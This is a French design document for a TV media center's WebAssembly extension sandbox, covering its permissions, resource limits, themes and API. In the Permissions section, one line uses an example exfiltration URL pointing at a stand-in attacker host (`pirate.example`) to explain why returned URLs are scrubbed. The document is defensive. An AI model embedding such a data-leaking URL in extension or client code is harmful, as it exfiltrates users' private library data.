# Extensions et thèmes

> Architecture du système d'extensions, isolation, permissions, format des thèmes.

Pour écrire une extension : [guide du développeur](../extensions/README.md).
Pour écrire un thème : [format des thèmes](../extensions/themes.md).
Pourquoi WebAssembly et `wasmi` : [ADR 0003](../adr/0003-moteur-extensions-wasmi.md).

## Vue d'ensemble

Une extension est un dossier (ou un `.zip`) qui contient :

- `manifest.toml` : identité, type, permissions, domaines, réglages ;
- `extension.wasm` : le code, compilé en WebAssembly.

Elle peut être de trois types :

| Type | Ce qu'elle apporte | Extension livrée |
|---|---|---|
| `source` | un catalogue en ligne (parcourir, chercher, lire) | `extensions/archive` (Internet Archive) |
| `metadata` | des informations sur les médias (notes, récompenses…) | `extensions/omdb` (OMDb) |
| `widget` | une carte sur l'accueil, réagit à la lecture | `extensions/sleeptimer` (minuteur de veille) |

Tout se fait depuis la TV (menu du profil → Extensions), sans redémarrer :
installer (depuis le catalogue ou un fichier), configurer, mettre à jour,
désactiver, désinstaller.

## Architecture

```text
 App TV ──HTTP──► api (routes /api/extensions/…, /api/home, /api/media/:id/extra)
   ▲                 │
   │ WebSocket       ▼
   │ (notification,  ExtensionHost (crates/extensions/src/host.rs)
   │  extension.*)   │  une entrée par extension active, verrou par extension
   │                 ▼
   │              Supervisor ──► fil dédié ──► WasmInstance (wasmi, sandbox)
   │                                               │ host_call (JSON)
   │                                               ▼
   └───────────── HostServices ◄── RealHost ◄── GuardedHost (permissions + domaines)
                  (api/src/ext_host.rs)
```

| Couche | Fichier | Rôle |
|---|---|---|
| Domaine | `crates/domain/src/extension/` | manifeste, types, permissions, réglages, statut |
| Cycle de vie | `crates/extensions/src/lifecycle.rs` | installation (dossier / zip), mise à jour, désinstallation |
| Moteur | `crates/extensions/src/wasm.rs` | charge et exécute le module WebAssembly |
| Supervision | `crates/extensions/src/supervisor.rs` | fil par extension, délais, arrêt sur plantage |
| Permissions | `crates/extensions/src/permissions.rs` | appels permis, domaines, réseau local refusé |
| Hôte | `crates/extensions/src/host.rs` | démarre / arrête selon la base, minuteries, événements |
| Services | `crates/api/src/ext_host.rs` | ce que le media center offre (médiathèque, lecteur, notifications) |
| Routes | `crates/api/src/http/extensions.rs` | API REST utilisée par la TV |
| TV | `apps/tv/lib/extensions/` | écran Extensions, permissions, réglages, sources, widgets |

L'hôte se resynchronise avec la base après chaque changement (installation,
activation, réglages) : une extension activée démarre, une extension
désactivée ou désinstallée s'arrête, une mise à jour remplace l'instance.
Rien d'autre n'est redémarré.

### Dialogue avec l'extension (ABI v1)

Tout passe en JSON, dans les deux sens :

- le cœur appelle une fonction de l'extension par son nom (`ek_call("search", {"query": "…"})`) ;
- l'extension répond `{"ok": …}` ou `{"err": "message"}` ;
- l'extension appelle l'hôte avec `host_call({"call": "http_get", "url": "…"})`,
  qui répond aussi `{"ok": …}` ou `{"err": …}`.

Le détail (exports, imports, encodage des pointeurs) est en tête de
`crates/extensions/src/wasm.rs`. Le SDK (`extensions/sdk`) le cache.

### Fonctions appelées selon le type

| Type | Fonction | Quand |
|---|---|---|
| `source` | `list_items {path, page}` | parcourir un dossier du catalogue |
| `source` | `search {query, page}` | recherche dans la source |
| `source` | `get_item {id}` | fiche d'un élément |
| `source` | `resolve_stream {id}` | « Lecture » : URL du flux, lue par le lecteur du cœur |
| `metadata` | `details {media}` | ouverture d'une fiche film (bloc « Informations ») |
| `metadata` | `search {kind, query, year}` / `fetch {kind, external_id}` | correction manuelle d'une fiche |
| `widget` | `render_widget` | affichage de l'accueil |
| tous | `on_action {action}` | bouton d'un widget ou d'une notification |
| tous | `on_timer` | rappel demandé avec `schedule` |
| tous (`playback.events`) | `on_event {type, media, position_s, duration_s}` | `playback.started`, `playback.paused`, `playback.ended`… (`media.kind` vaut `stream` pour une vidéo d'une source en ligne) ; à la fin, `{"prevent_default": true}` empêche d'enchaîner (avec `playback.control`) |

### Événements vers la TV (WebSocket `/api/ws`)

| Événement | Effet sur la TV |
|---|---|
| `notification` | bandeau en haut à droite (niveau, texte, boutons) |
| `extension.widget` | l'accueil recharge les widgets |
| `extension.status` | une extension a planté ou s'est bloquée : notification + statut « Plantée » |
| `preferences.changed` | le thème du profil a changé : il est rechargé |

## Isolation

Une extension ne peut **rien** faire seule. Le module WebAssembly n'a que sa
mémoire et deux fonctions importées (`host_call`, `host_result`) : pas de
fichiers, pas de réseau, pas d'horloge, pas de WASI. Tout passe par l'hôte,
qui vérifie les permissions à chaque appel.

| Risque | Protection | Valeur |
|---|---|---|
| boucle infinie, calcul trop long | carburant (nombre d'instructions par appel) | 10⁹ instructions (≈ 1 s) |
| appel qui ne rend pas la main | délai de l'appel ; l'extension est arrêtée | 20 s (deux requêtes réseau au plus) |
| mémoire | plafond de la mémoire linéaire | 64 Mo |
| module trop gros | refusé à l'installation | 32 Mo |
| messages énormes | taille maximale d'un message JSON | 8 Mo |
| réponses HTTP | taille et délai | 4 Mo, 8 s |
| stockage | quota par extension | 2 Mo |
| spam de notifications | quota | 6 par minute |
| minuteries | nombre et échéance | 8 en attente, 24 h au plus |
| erreurs répétées | arrêt après N échecs consécutifs | 3 |

Chaque extension tourne dans **son propre fil** ; un appel à la fois par
extension. Si elle plante (panique, `unreachable`, mémoire épuisée), se
bloque ou échoue trois fois de suite :

1. son instance est jetée, son statut passe à `crashed` avec la raison ;
2. l'utilisateur est prévenu (notification « … a été arrêtée : raison ») ;
3. le reste du media center continue normalement ;
4. elle redémarre quand l'utilisateur la réactive (écran Extensions).

Les extensions de test `extensions/tests/` (crash, loop, memory, sneaky)
prouvent ces protections ; elles tournent en CI
(`crates/extensions/tests/bundled.rs`).

### Installation

- Le paquet est copié dans `<data>/extensions/<id>/` : chemins absolus, `..`
  et liens symboliques refusés (zip-slip), taille limitée.
- L'identifiant (`tv.gloubi.archive`) n'accepte que lettres, chiffres, `.`,
  `-`, `_`.
- `api_version` plus récente que celle de l'hôte : refusée.
- Mise à jour : même identifiant, version plus récente. Si la nouvelle
  version demande **de nouvelles permissions**, elles doivent être
  acceptées à nouveau ; sinon la mise à jour est refusée.
- Désinstallation : dossier, données (`storage`) et réglages supprimés.

## Permissions

Le principe est celui d'un smartphone : l'extension déclare ses besoins
dans son manifeste, la TV les affiche avant l'installation, l'utilisateur
accepte ou refuse. Une permission non accordée = appel refusé.

| Permission | Autorise | Appels |
|---|---|---|
| `network` | internet, **seulement vers les domaines déclarés** (`domains`) et leurs sous-domaines | `http_get` |
| `library.read` | lire la médiathèque | `library_search`, `library_get` |
| `library.write` | ajouter des médias (extensions source) | — |
| `playback.control` | piloter le lecteur (pause, volume, stop…) | `playback` |
| `playback.events` | recevoir les événements de lecture, lire l'état du lecteur | `on_event`, `playback_state` |
| `storage` | garder ses propres données | `storage_get`, `storage_set` |
| `ui.home` | afficher un widget sur l'accueil | `widget_refresh`, `render_widget` |

Toujours permis (sans danger) : `log`, `notify` (quota), `now`, `schedule`,
`settings_get` (ses propres réglages).

Réseau : même avec `network`, sont refusés le réseau local et la machine
elle-même (`localhost`, `127.*`, `10.*`, `172.16-31.*`, `192.168.*`,
`169.254.*`, `*.local`, adresses IPv6 littérales) et tout schéma autre que
`http` / `https`. Les redirections sont suivies seulement vers des domaines
permis.

Réponses : toute adresse renvoyée par une extension (vignette, affiche,
lien `schéma://…`) passe par les mêmes contrôles que ses propres requêtes
(`scrub_urls`) ; sinon elle est remplacée par `null`. Sans cela, une
extension sans `network` pourrait faire charger par la TV une image
`https://pirate.example/?d=<médiathèque>` et faire sortir des données. De
même, l'URL de lecture d'une source (`resolve_stream`) doit viser un domaine
déclaré.

Réglages : un réglage `secret` (clé d'API) n'est jamais renvoyé en clair
aux apps (`••••••••`) ; renvoyer ce masque garde la valeur enregistrée.

Comptes : seuls les comptes non restreints installent, configurent ou
désinstallent (`admin_required` sinon). Le catalogue d'une source en ligne
n'est pas classifié : les profils restreints (enfants, invité) ne voient pas
« Sources en ligne » (`content_restricted`), comme pour un média sans
classification. Les widgets de l'accueil restent visibles par tous.

## Thèmes

Un thème est un dossier de `themes/` (configurable : `library.themes_dir`) :

```text
themes/alternative/
├── theme.json      # couleurs, police, forme, disposition de l'accueil
├── fonts/          # TTF / OTF + licence (OFL)
└── assets/         # images (mascotte facultative)
```

Format complet et règles de validation : [themes.md](../extensions/themes.md).

- **Complet** : couleurs, police, tailles, rayons, épaisseur du focus et
  disposition de l'accueil (rangées ou grande affiche, place des widgets,
  ordre des rangées, taille des affiches, mascotte).
- **Accessible** : un thème dont les contrastes ne respectent pas WCAG AA
  (texte 4,5:1, focus et interface 3:1) est refusé par le cœur.
- **À chaud** : le choix est enregistré dans les préférences du profil
  (`PATCH /api/me/preferences {"theme": …}`) ; la TV recharge les couleurs
  et la police, puis redessine tout l'arbre sans perdre l'état (écran
  ouvert, focus, lecture). Chaque profil garde son thème.
- **Sécurité** : seuls `fonts/` et `assets/` sont servis
  (`GET /api/themes/:id/files/…`), sans `..` ni lien symbolique.

Côté TV : `apps/tv/lib/theme/theme_controller.dart` (chargement),
`packages/design_system/lib/src/tokens.dart` (jetons dynamiques :
`AppColors`, `AppText`, `AppRadius`, `AppFocus`).

Thèmes livrés : **Nuit** (`default`, police Outfit) et **Gloubi Pop**
(`alternative`, police Fredoka, grande affiche à la une, Gloubi animé).

## API

| Méthode | Route | Rôle |
|---|---|---|
| GET | `/api/extensions` | extensions installées (statut, erreur, permissions, réglages masqués) |
| GET | `/api/extensions/catalog` | extensions installables (`library.extensions_catalog`) |
| POST | `/api/extensions/inspect` | lire un paquet sans l'installer (permissions à montrer) |
| POST | `/api/extensions` | installer `{path, accept_permissions}` |
| PATCH | `/api/extensions/:id` | activer / désactiver, réglages |
| POST | `/api/extensions/:id/update` | mettre à jour depuis un paquet |
| DELETE | `/api/extensions/:id` | désinstaller |
| GET | `/api/extensions/sources` | extensions source actives |
| GET | `/api/extensions/:id/browse`, `/search`, `/item` | parcourir une source |
| POST | `/api/extensions/:id/play` | lire un élément d'une source |
| GET | `/api/extensions/:id/widget` | contenu d'un widget |
| POST | `/api/extensions/:id/action` | bouton d'un widget |
| GET | `/api/home` | accueil, dont `widgets` |
| GET | `/api/media/:id/extra` | informations des extensions metadata |
| GET | `/api/themes`, `/api/themes/:id` | thèmes disponibles, détail |
| GET | `/api/themes/:id/files/*path` | police ou image d'un thème |

## Limites connues

- Les secrets (clés d'API) sont masqués dans l'API mais stockés en clair
  dans la base SQLite locale.
- La liste des domaines est vérifiée sur le nom, pas sur l'adresse IP
  résolue : un domaine déclaré qui pointerait vers le réseau local (DNS
  rebinding) n'est pas bloqué.
- Pas de signature des paquets : n'installez que des extensions de
  confiance (les permissions s'affichent avant).
